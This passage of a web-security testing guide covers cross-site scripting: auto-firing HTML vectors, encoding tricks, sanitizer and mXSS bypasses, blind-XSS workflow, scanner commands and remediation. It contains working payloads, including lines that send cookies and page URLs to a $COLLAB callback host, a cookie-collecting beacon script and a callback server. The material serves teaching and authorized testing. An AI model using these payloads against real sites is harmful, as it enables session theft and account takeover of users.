| `X-Content-Type-Options: nosniff` + JSON | Browser HTML rendering of JSON | Stored XSS where a client fetches JSON and writes fields to `innerHTML` | Sink is in the SPA; server headers do not help |

### 6.1 Tag, attribute, and element tricks

**Auto-firing vectors (no user interaction):**

```html
<img src=x onerror=alert(1)>                          <!-- error handler -->
<svg onload=alert(1)>                                  <!-- load handler -->
<svg><script href=data:,alert(1)></script></svg>       <!-- SVG script -->
<iframe srcdoc="<script>alert(1)</script>"></iframe>   <!-- same-origin doc; inherits CSP -->
<iframe src="data:text/html,<script>alert(1)</script>"></iframe> <!-- opaque origin -->
<body onpageshow=alert(1)>
<input autofocus onfocus=alert(1)>                     <!-- focus handler -->
<details open ontoggle=alert(1)>                       <!-- toggle on parse -->
<video><source onerror=alert(1)></video>
<marquee onstart=alert(1)>x</marquee>                  <!-- legacy, still parsed by HTML5 -->
<style>@keyframes x{}</style><div style="animation-name:x" onanimationstart="alert(1)"></div>
```

**Tag constructs that bypass allowlists or lexical filters:**

| Construct | Example | Use |
|---|---|---|
| Custom/unknown element with global handlers | `<x-foo tabindex=0 autofocus onfocus=alert(1)>` | Tag allowlists that only enumerate known tags miss handlers on unknown elements |
| `<details open ontoggle>` | `<details open ontoggle=alert(1)>` | Tag name rarely blocklisted |
| `<svg>`/`<math>` foreign content | `<svg><a xlink:href="javascript:alert(1)"><text>x</text></a></svg>` | Different namespace; `xlink:href`, `<script>`, `<animate>` parsers |
| `srcdoc` | `<iframe srcdoc="&lt;script&gt;alert(parent.origin)&lt;/script&gt;">` | HTML-in-attribute sink; same-origin unless `sandbox` without `allow-same-origin` |
| `data:` iframe | `<iframe src="data:text/html,<script>fetch('https://$COLLAB/p')</script>">` | Script executes in opaque origin: beacons/phishing; blocked by CSP `frame-src`/`child-src` |
| `object` / `embed` | `<object data="javascript:alert(1)">`, `<object data="data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==">` | Alternate navigation/script sinks |
| `base` hijack | `<base href="https://$ATTACKER/">` | All relative URLs, forms and script `src` on the page now resolve to attacker |
| `meta` refresh | `<meta http-equiv="refresh" content="0;url=https://$ATTACKER/">` | Redirect/phishing; `javascript:` in refresh is ignored by modern browsers |
| `form` / `formaction` | `<form action="javascript:alert(1)"><input type=submit autofocus onfocus=this.form.submit()></form>`, `<button formaction="javascript:alert(1)">` | Scheme filters that only inspect `href`/`src`; `formaction` needs activation unless combined with auto-submit |
| `<base target>` + `<form>` | `<base target="x"><form id=f action="//$ATTACKER">…` | Tabnabbing/phishing layout without JS |

Browser behavior for exotic vectors (`javascript:` in `iframe src`, `object data`, `meta refresh`) changes across engines and releases. Verify in the actual target browser; never assume a payload list from 2018 still fires.

### 6.2 Encoding and obfuscation layer map

| Layer | What decodes it | Example | Notes |
|---|---|---|---|
| HTML entities | HTML parser (text and attribute values) | `&#106;avascript:`, `&colon;`, `&Tab;`, `&#x28;` | Never decoded inside `<script>` raw text or `<style>` raw text |
| URL percent-encoding | Server/framework and JS `decodeURIComponent` | `%22%27%3Cscript%3E` | One decode per layer; useful against WAFs that do not decode |
| Double URL encoding | Two decode passes in app | `%2522` → `%22` → `"` | Only effective if the app decodes twice |
| JS escapes | JS engine when parsing a string literal | `\u0061lert(1)`, `\x61lert(1)`, `\u{61}` | Only valid where a JS string literal is already being parsed; do not help raw HTML breakout |
| Unicode normalization | App normalizer (NFKC/NFKD) | Fullwidth `<`/`：` folded to ASCII before sink | Exploits validators that check pre-normalization |
| Case and comments | Browser HTML/JS parser | `<ScRiPt>`, `<img/src=x/onerror=alert(1)>`, `ja/**/vascript:` | Case filters vs case-insensitive HTML; `/**/` is *not* stripped inside a URL scheme, test carefully |
| Whitespace/control chars | HTML tokenizer, URL parser | `%0a`/`%0d`/`%09` in requests; literal tab in attrs; `</script%09>` | URL scheme parser strips tab/newline; HTML tags allow newline before `>` |
| Null bytes | Legacy C string truncation in old servers | `%00` | Rare in modern stacks; can still desync old filters vs parsers |
| Character set tricks | Browser decoding using `charset` | UTF-7 (`+ADw-script+AD4-`) when charset is attacker-influenced; ISO-2022-JP/Shift_JIS lead bytes with old PHP escaping | Modern browsers remove UTF-7 support; verify charset is declared (`Content-Type` + `<meta charset>`) |
| `atob`/base64 | JavaScript at runtime | `eval(atob('YWxlcnQoZG9jdW1lbnQuZG9tYWluKQ=='))` | Hides keywords/strings from WAF and length filters |

Discipline: for every layer, name the decoder and the order. A WAF sees the wire bytes; the HTML parser sees entity-decoded bytes; the JS engine sees escape-decoded source. A payload works only if it is valid for the *last* parser after all decoders.

### 6.3 Sanitizer bypass (conceptual)

Sanitizers (DOMPurify in browsers, OWASP Java HTML Sanitizer, Bleach/nh3, Rails `sanitize`, `sanitize-html` in Node) parse untrusted HTML into a tree, remove disallowed nodes/attributes/URL schemes per a policy, then serialize. They are much better than regexes or blocklists, but they are **not a substitute for contextual encoding of plain-text fields**, and they fail when used wrongly.

**Where sanitizer bypasses come from:**

1. **Mutation XSS (mXSS).** The sanitizer's serialized output is re-parsed by another `innerHTML` in the page. Differences between the sanitizer's parse/serialize and the browser's re-parse (namespaces, `<math>`, `<svg>`, `<table>`, `<mglyph>`, `<noscript>`, `<style>`, `<template>`, comment handling, `title` attributes) can turn inert text into live markup on the second parse. The classic payload shape:

   ```html
   <math><mtext><table><mglyph><style><!--</style><img title="--><img src=1 onerror=alert(1)>">
   ```

   This is a historical DOMPurify mXSS example, not a universal bypass. It illustrates the pattern: namespace-conflicting markup plus comments and attribute values that the sanitizer serializes differently than the browser re-parses.

2. **Namespace confusion.** HTML vs SVG vs MathML parsing rules differ (`<style>`, `<title>`, `<script>`, `<a>`, `<annotation-xml>`, integration points). A sanitizer that checks "is this a `<script>` in HTML?" may miss `<script>` inside SVG/MathML or fail to predict how the HTML parser re-homes nodes when it serializes a tree.
3. **Version-specific bypasses.** DOMPurify has had public mXSS and logic bypasses fixed over time. Any pinned old version should be treated as suspect; check the version (bundle content, `purify.version` if exposed) and test against the current release's behavior in a lab. "Latest DOMPurify + strict CSP + Trusted Types" is defensible; "DOMPurify from 2019" is not.
4. **Configuration drift.** `ALLOW_UNKNOWN_PROTOCOLS`, `ADD_TAGS: ['iframe','style','form']`, `ADD_ATTR: ['srcdoc','target']`, `WHOLE_DOCUMENT`, `IN_PLACE` on a live DOM, `RETURN_DOM` followed by careless insertion, disabling `FORBID_TAGS`/`FORBID_ATTR`, or passing attacker-influenced config. Each widens the attack surface; custom hooks (`uponSanitizeAttribute`) written by the app are a common bug source.
5. **Sanitizing the wrong stage or context.** Sanitizing HTML then embedding the result inside an attribute (`<div data-html="$clean">` then `el.dataset.html` → `innerHTML` is still sanitized HTML, but placing it in a `<script>` string or an `onclick` is not); sanitizing markdown *before* markdown rendering (renderer then emits `<script>` from raw markdown/HTML); server sanitizer + client-side re-render with a different parser or DOM clobbering.
6. **URL scheme normalization differences.** Browsers strip control characters/spaces and HTML-decode entities before checking the URL scheme; sanitizers that check the raw attribute value miss `java\tscript:`, `&#106;avascript:`, or `javascript :` (with HTML whitespace normalization in older engines). A robust sanitizer resolves the URL and enforces an explicit allowlist of schemes and rejects leading control chars; verify it does.
7. **Prototype pollution / clobbering the sanitizer.** Polluting `Object.prototype` (see [19-prototype-pollution-client-side.md](19-prototype-pollution-client-side.md)) before the sanitizer runs can change config objects if the library reads inherited properties; DOM clobbering can shadow globals the app relies on. Keep sanitizer configs frozen and run sanitization in an isolated scope.

**Allowlist audit checklist:** Does it allow raw HTML at all? If yes, which tags and attributes? Are URL-bearing attributes (`href`, `src`, `xlink:href`, `action`, `formaction`, `data`, `srcdoc`, `poster`) URL-parsed and scheme-checked? Is `style` allowed (CSS exfil)? Are `iframe`/`object`/`embed`/`form` allowed? Is `target` allowed with `rel` omitted? Does the client re-serialize and re-insert? Does the app also sanitize on output (not only input), and does it sanitize in the **same context**? For plain-text fields, the right answer is to reject HTML entirely and encode on output, not to run a sanitizer.

### 6.4 CSP in one paragraph

CSP is a mitigation and a vulnerability amplifier. A strict policy (`script-src 'nonce-…' 'strict-dynamic'` with per-request nonces, `object-src 'none'`, `base-uri 'none'`, `require-trusted-types-for 'script'`) turns most HTML-injection XSS into non-execution; a loose one (`'unsafe-inline'`, broad host allowlists, JSONP CDNs, `cdn.example.com` with uploads, `data:`/`blob:` in `script-src`) can often be bypassed. Nonce reuse, DOM XSS with an existing script gadget, JSONP endpoints, Angular/JS-library gadgets, and dangling markup are typical bypasses. Full analysis and payloads: [bypass/02-csp-bypass.md](../bypass/02-csp-bypass.md).

---

## 7. Blind / OOB / edge cases

### 7.1 Blind XSS workflow

Blind XSS is stored or reflected payload that executes in a context you cannot see: an admin panel, support ticket viewer, CRM, log dashboard, PDF/headless-browser export, or moderation queue. The only reliable signal is an **out-of-band callback to you**.

Workflow:

1. Identify surfaces likely to be rendered to internal staff or bots: contact forms, feedback, support tickets, "report abuse", profile fields, file names, User-Agent/log-injection fields, order notes, webhook payloads, review queues, analytics events, error trackers.
2. Inject **short** payloads that call back to `$COLLAB` (Burp Collaborator or self-hosted interactsh). Use an identifier per field so you know which surface fired.
3. Watch callbacks: record time, request path, `User-Agent`, `Referer` (reveals the internal page URL), and headers.
4. On first callback, do **not** escalate until you know the viewing context. Then decide whether origin-privilege (same-origin API) is needed for impact, and keep it minimal.
5. Report the callback timestamp, the field, and the internal tool's User-Agent/Referer; redact any employee data.

Payload set for blind contexts (CSP may block inline; external script loading is an alternative):

```html
<script src="https://$COLLAB/b.js"></script>
<img src="https://$COLLAB/i?u=ITEM42&d='+encodeURIComponent(document.domain)">
<script>new Image().src='https://$COLLAB/i?u=ITEM42&d='+encodeURIComponent(location.href+'|'+document.cookie)</script>
<svg onload="fetch('https://$COLLAB/s?u=ITEM42&d='+encodeURIComponent(document.cookie+' | '+location.href))">
<iframe srcdoc="<img src=x onerror='fetch(&quot;https://$COLLAB/sr?u=ITEM42&quot;)'>"></iframe>
```

For a blind payload that must survive HTML sanitizers or quote-mangling, external script loading is the smallest:

```html
<script src="https://$COLLAB/b.js"></script>
<img src=x onerror="import('https://$COLLAB/b.js')">
```

Where `b.js` is a tiny script you control that collects context and sends a beacon:

```js
// b.js served from $COLLAB (only for authorized tests)
new Image().src = 'https://$COLLAB/ctx?u=ITEM42&o=' + encodeURIComponent(location.origin)
  + '&p=' + encodeURIComponent(location.pathname) + '&c=' + encodeURIComponent(document.cookie)
  + '&ua=' + encodeURIComponent(navigator.userAgent);
```

**Small self-hosted collector.** When you cannot use Burp Collaborator/interactsh, run a minimal HTTP collector on a host you control (with TLS terminated in front — Caddy/nginx — if the payload fires on an HTTPS page, because mixed-content browsers block `http:`):

```python
# collector.py — logs blind-XSS callbacks as JSON lines; authorized lab use only
from http.server import BaseHTTPRequestHandler, HTTPServer
import datetime, json

class H(BaseHTTPRequestHandler):
    def do_GET(self):
        print(json.dumps({"t": datetime.datetime.now(datetime.timezone.utc).isoformat(), "path": self.path,
                          "ua": self.headers.get("User-Agent"), "ref": self.headers.get("Referer")}), flush=True)
        self.send_response(200); self.send_header("Content-Type", "application/javascript")
        self.send_header("Access-Control-Allow-Origin", "*"); self.end_headers()
        self.wfile.write(b"//ok")
    def log_message(self, *a): pass

HTTPServer(("0.0.0.0", 8000), H).serve_forever()
```

### 7.2 Other blind and edge cases

- **Blind DOM XSS in bots.** Headless browsers used for previews/screenshots execute the page's JavaScript; a `$COLLAB` callback from a DOM sink still confirms execution even though the server response never contains the payload.
- **Stored payloads with delayed firing.** Email digests, nightly exports, PDF batches, and cached "latest activity" widgets may fire hours later or in a different app. Use per-payload identifiers and note the time-to-callback.
- **SVG and XML contexts.** Standalone SVG served as `image/svg+xml` can execute `<script>` and event handlers when opened top-level or via `<object>`/`<embed>`, but not when used as `<img src=...>`. SVG uploaded and later linked from the same origin is a common stored XSS path.
- **PDF generators.** If the generator is a headless browser rendering attacker HTML, callbacks fire in the generator's network context; if it is a template-based converter, expect SSRF/file-read primitives instead (see [06-ssrf.md](06-ssrf.md)).
- **Non-browser clients.** `Content-Type: text/html` on JSON is XSS in old browsers and some webviews; check mobile/desktop webviews, Electron `loadURL` with `nodeIntegration`, and legacy IE/Edge behavior only when in scope.
- **`postMessage` chains.** An XSS or open popup can post messages to a victim window; origin-check bugs in the receiver turn cross-origin messages into DOM XSS. Test both directions.
- **DOM clobbering.** HTML injection without script execution can still clobber globals (`<img name="config">`, `<form id="defaultAvatar">`), redirect script URLs, or break sanitizer assumptions — see [19-prototype-pollution-client-side.md](19-prototype-pollution-client-side.md).
- **Cache and CDN interactions.** Reflected payloads behind a cache (unkeyed headers, path confusion) become stored mass-XSS; check `X-Cache`/`Age`/`CF-Cache-Status` before dismissing a reflected finding. See [17-cache-poisoning-deception.md](17-cache-poisoning-deception.md).

---

## 8. Chains

| Primitive | Chain | Result | Details |
|---|---|---|---|
| Reflected/stored/DOM XSS | → token/CSRF scraping → forced email/password/MFA change | Account takeover | [chains/02-xss-to-account-takeover.md](../chains/02-xss-to-account-takeover.md) |
| XSS with `HttpOnly` cookies | → same-origin `fetch` + CSRF-token scrape → state-changing request | Full session-equivalent action authority | [vulns/04-csrf.md](04-csrf.md), [chains/02-xss-to-account-takeover.md](../chains/02-xss-to-account-takeover.md) |
| Stored XSS | → blind callback from admin/support tool | Privileged-origin compromise | Section 7 |
| Stored XSS + writable surfaces | → self-replicating payload concept | Worm / mass compromise (concept only) | [chains/00-chain-engineering.md](../chains/00-chain-engineering.md) |
| Reflected XSS + cached parameter/header | → cache poisoning | Mass stored XSS on every visitor | [17-cache-poisoning-deception.md](17-cache-poisoning-deception.md), [chains/06-request-smuggling-to-cache-poison.md](../chains/06-request-smuggling-to-cache-poison.md) |
| XSS → browser-origin fetch to internal hosts | → blind internal service probing / CORS-misconfigured admin APIs | SSRF-ish internal recon (browser-limited) | [06-ssrf.md](06-ssrf.md), [05-cors.md](05-cors.md) |
| XSS + uploaded HTML/SVG file | → stored payload on same origin | Persistent XSS with reliable URL | [11-file-upload.md](11-file-upload.md) |
| XSS + CSP misconfiguration | → same-origin JSONP/upload gadget/nonce theft | Execution despite CSP | [bypass/02-csp-bypass.md](../bypass/02-csp-bypass.md) |
| XSS + client-side prototype pollution | → gadget hijacking of existing JS | DOM XSS in framework apps | [19-prototype-pollution-client-side.md](19-prototype-pollution-client-side.md) |

---

## 9. Real-world patterns

1. **SPA frameworks protect their own templates, not your HTML.** React escapes `{userInput}` in JSX; `dangerouslySetInnerHTML` does not. Vue escapes `{{ }}`; `v-html` does not. Angular escapes interpolation; `[innerHTML]` is sanitized by default but `bypassSecurityTrustHtml`/`bypassSecurityTrustScript`/`DomSanitizer` opt-outs and Angular template compilation of attacker HTML are classic sinks. The bug usually appears where Markdown, WYSIWYG content, or "rich" API fields are rendered.
2. **Legacy DOM code is still everywhere.** `element.innerHTML = userInput`, `$('.preview').html(data)`, `$(location.hash)`, `document.write('<p>'+q+'</p>')`, `insertAdjacentHTML`, and template strings assembled by hand remain top DOM-XSS sources in jQuery-based admin panels and older SPAs.
3. **Markdown renderers with raw HTML enabled.** `marked`, `markdown-it` (`html: true`), `Showdown`, and many CMS plugins pass through raw HTML. Sanitizing *before* rendering or relying on the renderer's `sanitize` option (removed in many libraries) leaves XSS. If user HTML must be allowed, sanitize **after** markdown rendering with a maintained sanitizer and strict URL schemes.
4. **Rich-text editors and page builders.** Output from Quill/TinyMCE/CKEditor is HTML; server-side allowlists that trust a "safe tag" list but forget attributes, or use regex to strip `on*`, are routinely bypassed by pasting payloads or submitting directly to the API.
5. **Rich previews, PDFs, and admin tools create blind XSS.** Customer names, ticket subjects, uploaded file names, and log lines get rendered in internal dashboards and headless-Chrome report generators that your target's WAF and CSP do not cover.
6. **Sanitizer and library versions drift.** An app pinned to an old DOMPurify, an old Angular/Handlebars, or a vulnerable client bundle months behind the fix is a common finding, especially after a frontend framework upgrade. Check the actual loaded bundle, source maps, and version strings.
7. **CSP is often half-deployed.** `default-src 'self'` without nonces, an `'unsafe-inline'` fallback, a broad CDN allowlist, `base-uri` left open, or a nonce that is static across responses — all create bypass routes. Always record the full policy and test against the actual browser.
8. **Header and file metadata reflections.** `X-Forwarded-Host` reflected in links, `User-Agent` in admin "active sessions" tables, uploaded filenames in S3/static directories, and EXIF comments in photo galleries are real bug-bounty sources because testers focus on visible query parameters only.
9. **JSON APIs are not safe by default.** If the response is `application/json`, direct XSS is unlikely, but the frontend often takes JSON fields and inserts them into the DOM. Trace the field to the client sink; test the stored value as it appears in the UI, not only in the API response.

---

## 10. Tooling and automation

### 10.1 Burp Suite and browser tooling

- **Repeater + browser-rendered response**: iterate payloads per context, then right-click → "Request in browser" to see actual execution. Confirm in DevTools Console/Elements.
- **Burp Scanner**: performs context-aware reflected/stored/dom scans and detects some DOM sinks; validate every finding manually.
- **DOM Invader (Burp browser)**: enable the DOM XSS extension, set a canary, browse the app, then inspect "DOM XSS" and "postMessage" tabs; use "Inject canary into all sources", "Message details" to replay and modify cross-window messages, and "Scan" to test sinks automatically. Record the exact source→sink chain for the report.
- **Burp Collaborator**: OOB confirmation and blind XSS callbacks; use unique subdomains per field and watch DNS/HTTP interactions.
- **DevTools**: Sources breakpoints on `innerHTML`, `eval`, `Function`, `setTimeout`, `postMessage`; copy the stack trace to locate the source parser; `$0`/DOM breakpoints for element mutations.

### 10.2 CLI tools

```bash
# Quick manual reflection check with context
curl -sk "https://$TARGET/search?q=XSSCANARY7f3a" | grep -o '.\{0,60\}XSSCANARY7f3a.\{0,60\}'

# dalfox — parameter/DOM scanning with blind callback; keep concurrency low on shared targets
dalfox url "https://$TARGET/search?q=test" --blind "https://$COLLAB" --deep-domxss --skip-bdiff -o dalfox.txt
dalfox file urls.txt --blind "https://$COLLAB" --worker 4 --delay 200

# XSStrike — context analysis and crawler on an authorized target
python3 xsstrike.py -u "https://$TARGET/search?q=test" --crawl
python3 xsstrike.py -u "https://$TARGET/search?q=test" --blind "https://$COLLAB"

# xssrecon — reflection/parameter recon helper (use per repo docs; scope-limited)
xssrecon -u "https://$TARGET/" -p q,search,name --crawl 2>/dev/null

# interactsh-client — alternative OOB collaborator (run in a background terminal)
interactsh-client -v
```

- **dalfox**: best for context-aware scanning, DOM sinks, and blind callbacks; verify every hit in a real browser; never run against hosts outside scope or with payloads that alter data.
- **XSStrike / XSStrike-style fuzzers**: useful for context/parser inference; payloads are noisy and WAF-triggering, so manual follow-up is required.
- **`xssrecon`**: recon helper for discovering reflected parameters and contexts; treat its output as candidate URLs for manual confirmation.
- **ezXSS / XSS Hunter (concept)**: self-hosted blind-XSS platforms that issue per-target payloads and log callbacks (origin, DOM, cookies, screenshots, IP/UA). If you use one, host it yourself on a domain you control, keep payload IDs per field, and never collect data beyond what's authorized. A single `$COLLAB` endpoint plus the collector in Section 7.1 covers most needs.

### 10.3 Automation cautions

- Automated scanners miss DOM XSS that requires interaction, mXSS, `postMessage` flows, CSP-constrained contexts, and sanitized rich-text paths. Treat scanner output as leads.
- Rate-limit scanners; avoid payloads that call `alert()` in loops, navigate away, or fill storage with megabytes of data.
- Use unique per-test callbacks and timestamps so you can attribute execution to the right field.

---

## 11. Remediation

### 11.1 Root cause

1. **Contextual output encoding at the sink.** Encode every untrusted value according to the destination grammar, at the moment of output:
   - HTML text and quoted attribute values: HTML entity encoding (`<`, `>`, `&`, `"`, `'`).
   - JavaScript string/JSON values: JavaScript/JSON escaping (`<` as `\u003c`, `>` as `\u003e`, `&` as `\u0026`, plus quotes/backslashes); prefer JSON serialization with HTML-safe escaping for inline `<script>` data.
   - CSS: CSS hex escaping, allowlisted values only; never place untrusted data in `style` attributes.
   - URLs: parse, then allowlist schemes (`https:`, `http:` if needed, `mailto:`), and reject control characters; HTML-encode the final URL for the attribute. Do not accept arbitrary schemes in `href`/`src`/`action`/`formaction`/`srcdoc`.
   - HTML attributes: quote every attribute; never build attributes from untrusted data.
2. **Auto-escaping templating by default; remove manual escape opt-outs.** Ban `|safe`, `Markup`, `v-html`, `dangerouslySetInnerHTML`, `[innerHTML]`/`bypassSecurityTrust*`, `{!! !!}`, `|raw`, `<%- %>` on user-influenced data in review/lint. Where rich HTML is a product requirement, sanitize it with a maintained allowlist sanitizer on the **server** (and/or the client) **after** any Markdown conversion, and render the sanitized result only in the intended HTML context.
3. **Use safe DOM APIs.** `textContent`, `createElement` + `textContent`, `setAttribute` with validated values, `contextualFragment` only on sanitized markup. Avoid `innerHTML`, `outerHTML`, `document.write`, `eval`, `Function`, string-argument `setTimeout`/`setInterval`, and `$(...)` with user input. In sanitized rendering paths, adopt **Trusted Types** (`require-trusted-types-for 'script'`) with a default policy that routes HTML through the sanitizer.
4. **Markdown and rich text.** Disable raw HTML by default (`html: false`) or sanitize the rendered HTML with a strict allowlist and URL scheme policy. Use the sanitizer's current version, pin it, and add regression payloads to CI.

### 11.2 Defense in depth

- **CSP with nonces and `strict-dynamic`**: per-response random nonce, `script-src 'nonce-…' 'strict-dynamic'` (with object-src 'none', base-uri 'none', frame-ancestors), no `'unsafe-inline'`, no wildcard/CDN allowlists, and Trusted Types enabled. CSP is a mitigation, not a substitute for encoding.
- **Cookie hygiene**: `HttpOnly`, `Secure`, `SameSite=Lax` or `Strict` on session cookies; `__Host-` prefix; avoid long-lived session cookies; rotate on privilege change. `HttpOnly` does not stop forced actions, so keep CSRF tokens/Origin checks.
- **Safe sinks for URL/href**: server-side URL parser + scheme allowlist; `rel="noopener noreferrer"` with `target="_blank"`; never render user-supplied `srcdoc`.
- **SRI and pinned versions**: Subresource Integrity for third-party scripts, CSP `require-sri-for`-style controls where available, regular dependency updates for DOMPurify, frameworks, and rich-text libraries.
- **Email and non-browser contexts**: sanitize templates server-side for the email client's HTML subset, avoid injecting raw user HTML into emails, apply the same output encoding to admin/export/PDF pipelines.
- **WAF/RASP as detection**: alert on XSS-like payloads in parameters, anomalies in admin panels, and unexpected `$TARGET` pages making outbound callbacks; do not rely on it as a fix.
- **Testing**: SAST/CodeQL/semgrep rules for dangerous sinks, DAST in CI, dependency review for sanitizer/framework CVEs, and manual context tests on every new template/endpoint.

---

## 12. Checklist

- [ ] Mapped every reflection and storage point per parameter, header, body field, filename, and URL fragment
- [ ] Identified the exact HTML/JS/URL/CSS/DOM context and encoding applied at the sink
- [ ] Tested each context with a minimal proof; confirmed execution in a real browser (`alert(document.domain)` or callback)
- [ ] Distinguished reflected vs stored vs DOM vs blind; recorded the source→sink/data-flow where applicable
- [ ] Verified DOM sources (`location.*`, `postMessage`, `window.name`, storage) and sinks (`innerHTML`, `eval`, etc.)
- [ ] Tested `postMessage` handlers for origin-check flaws
- [ ] Recorded CSP, cookie flags (`HttpOnly`, `Secure`, `SameSite`), and sanitizer in use
- [ ] If blocked: identified the mechanism (blocklist, sanitizer, WAF, CSP) before bypass work; tested bypass only as needed
- [ ] Tested sanitizer/mXSS round-trips if HTML sanitization is in the path
- [ ] Tested blind XSS callbacks on admin/support/internal surfaces with unique identifiers
- [ ] For impact: used origin-privilege proof with a test account; redacted tokens/PII; minimized data accessed
- [ ] Checked chaining opportunities (CSRF-token bypass, cache poisoning, internal fetch) and labeled speculative steps
- [ ] Cleanup: test comments/profile fields/tickets removed or flagged, callbacks archived, no persistence left
- [ ] Report includes raw request/response, context, payload, browser proof, root cause, impact, and fix

---

## 13. Labs and references

- **PortSwigger Web Security Academy — XSS**: reflected, stored, DOM, and "expert" labs (contexts, `innerHTML`, jQuery, Angular, CSP bypass, dangling markup, `postMessage`-adjacent client-side labs). Labs: [labs.md](../labs.md).
- **OWASP**: XSS Prevention Cheat Sheet, DOM-based XSS Prevention Cheat Sheet, Content Security Policy Cheat Sheet, XSS Filter Evasion Cheat Sheet (historical payload taxonomy), WSTG-CLNT-01/INPV-01/INPV-02.
- **PortSwigger Research**: "DOM-based XSS" papers, "Bypassing CSP" and "Trusted Types" research, "Mutation XSS" write-ups, "Hunting for DOM XSS" articles.
- **DOMPurify** documentation and release notes; **Trusted Types** (W3C / web.dev) documentation.
- **HTML Standard**: tokenizer states, script data, RCDATA/rawtext elements, URL parsing rules — the source of truth for context behavior.
- **Practice apps**: OWASP Juice Shop (DOM and stored XSS challenges), DVWA (reflected/stored/DOM XSS), bWAPP, WebGoat, HackTheBox/TryHackMe web challenges, Google XSS Game.
- **Tooling docs**: Burp DOM Invader, dalfox, XSStrike, interactsh, Playwright/Puppeteer for lab verification.

**Next:** [04 CSRF](04-csrf.md) · [Chains: XSS → account takeover](../chains/02-xss-to-account-takeover.md) · [CSP bypass](../bypass/02-csp-bypass.md) · [Payload card](../payloads/xss.md) · [WAF/filter bypass](../bypass/00-waf-filter-bypass.md)
